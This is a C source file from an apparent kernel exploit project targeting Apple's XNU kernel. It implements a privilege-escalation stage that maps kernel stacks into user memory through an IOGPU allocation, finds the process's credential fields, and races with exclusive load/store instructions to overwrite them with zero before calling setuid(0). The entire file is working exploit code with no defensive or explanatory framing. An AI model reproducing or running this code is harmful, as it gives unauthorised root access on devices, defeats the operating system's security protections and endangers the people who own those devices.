//
//  ucred.c
//  darksword-kexploit-fun
//
//  Created by seo on 12/2/26.
//

#include "ucred.h"
#include "kstack.h"
#include "IOGPU.h"
#include "aarch64_exclusive.h"
#include "../kexploit/krw.h"

extern struct WeirdTrickContext gWeirdTrickContext;
struct kstack_spin_gid_ctx gKstackSpinGidCtx;

void kstack_spin_setgid(void *ctx)
{
    setgid(((struct kstack_spin_gid_ctx *)ctx)->gid);
}

// ref: permissions::RORestrictedUcredPatcher::RaceSetgidCredOnKernelStack @ 0x5A7228
#define KSTACK_CRED_TRIPLE_LEN   3     /* cr_uid, cr_ruid, cr_svuid */
#define KSTACK_CRED_SCAN_RETRIES 256
static int kstack_ucred_find_gid_triple(const uint32_t *page, int words, gid_t cur_gid)
{
    for (int spin = 0; spin < KSTACK_CRED_SCAN_RETRIES; spin++) {
        for (int w = words - KSTACK_CRED_TRIPLE_LEN; w >= 0; w--) {
            if (page[w] == cur_gid
                && page[w + 1] == cur_gid
                && page[w + 2] == cur_gid) {
                return w;
            }
        }
    }
    return -1;
}

// ref: permissions::RO2RestrictedUcredPatcher::WeirdCredTrick @ 0x5A859C
int kstack_ucred_race_stack(void *stack_uaddr, size_t span, gid_t current_gid, int rounds)
{
    if (!stack_uaddr || span < 128) {
        return -1;
    }
    uint32_t *page  = (uint32_t *)stack_uaddr;
    const int words = (int)(span / 4);

    for (int relocate = 0; relocate < 8; relocate++) {
        int hit = kstack_ucred_find_gid_triple(page, words, current_gid);
        if (hit < 0) {
            continue;
        }
        uint32_t *p = &page[hit];
        for (int i = 0; i < rounds; i++) {
            uint32_t observed = ldxr32(p);
            if (observed != current_gid) {
                clrex();
                continue;
            }
            if (stxr32(0, p) != 0) {    // cr_uid -> 0
                continue;
            }
            
            // HAXX
            posix_cred_t *pc = (posix_cred_t *)p;
            pc->cr_ruid = 0;
            pc->cr_svuid = 0;
            pc->cr_ngroups = 1;
            memset(pc->cr_groups, 0, sizeof(pc->cr_groups));

            if (geteuid() == 0) {
                return 0;
            }
        }
    }
    return geteuid() == 0 ? 0 : -1;
}

int patch_ucred_structure(void) {
    int r = kmem_alloc_data_via_iogpu_nq();
    printf("[%s:%d] kmem_alloc_data_via_iogpu_nq ret: %d\n", __FUNCTION__, __LINE__, r);
    
    //    khexdump(gWeirdTrickContext.kaddr[0], 0x10);
    //    memset((void*)gWeirdTrickContext.uaddr[0], 0x41, 1);
    //    khexdump(gWeirdTrickContext.kaddr[0], 0x10);
    //    memset((void*)gWeirdTrickContext.uaddr[0], 0, 1);
    
    r = kstack_seed_stack_freelist();
    printf("[%s:%d] kstack_seed_stack_freelist ret: %d\n", __FUNCTION__, __LINE__, r);
    
    r = kstack_park_workers();
    printf("[%s:%d] kstack_park_workers ret: %d\n", __FUNCTION__, __LINE__, r);
    
    uint32_t mapped_stack_count = kstack_find_workers_on_our_stacks();
    printf("[%s:%d] mapped_stack_count: %u, workers are parked on seeded kernel stacks\n", __FUNCTION__, __LINE__, mapped_stack_count);
    
    // find candidates
    uint32_t *candidates_idx = calloc(gWeirdTrickContext.worker_count, sizeof(uint32_t));
    uint32_t  candidate_cnt = 0;
    for (uint32_t i = 0; i < gWeirdTrickContext.worker_count; i++) {
        if (gWeirdTrickContext.workers[i].stack_uaddr) {
            candidates_idx[candidate_cnt++] = i;
        }
    }
    
    //
    int race_rc = -1;
    for (uint32_t i = 0; i < candidate_cnt && race_rc != 0; i++) {
        uint32_t candidate_idx = candidates_idx[i];

        gKstackSpinGidCtx.gid = getgid();
        if (kstack_release_worker(candidate_idx, kstack_spin_setgid, &gKstackSpinGidCtx) != 0)   continue;
        usleep(50000);

        race_rc = kstack_ucred_race_stack(gWeirdTrickContext.workers[candidate_idx].stack_uaddr, 0x4000, gKstackSpinGidCtx.gid, 0x10000);

        if (race_rc != 0) {
            kstack_stop_worker(candidate_idx);   
        }
    }
    free(candidates_idx);
    
    //
    r = kstack_unpark_workers();
    printf("[%s:%d] kstack_unpark_workers ret: %d\n", __FUNCTION__, __LINE__, r);
    
    if (race_rc == 0) {
        setuid(0);
        seteuid(0);
        setgid(0);
        setegid(0);
    }
    
    //
    r = kmem_alloc_data_via_iogpu_nq_restore();
    printf("[%s:%d] kmem_alloc_data_via_iogpu_nq_restore ret: %d\n", __FUNCTION__, __LINE__, r);
    
    return race_rc;
}
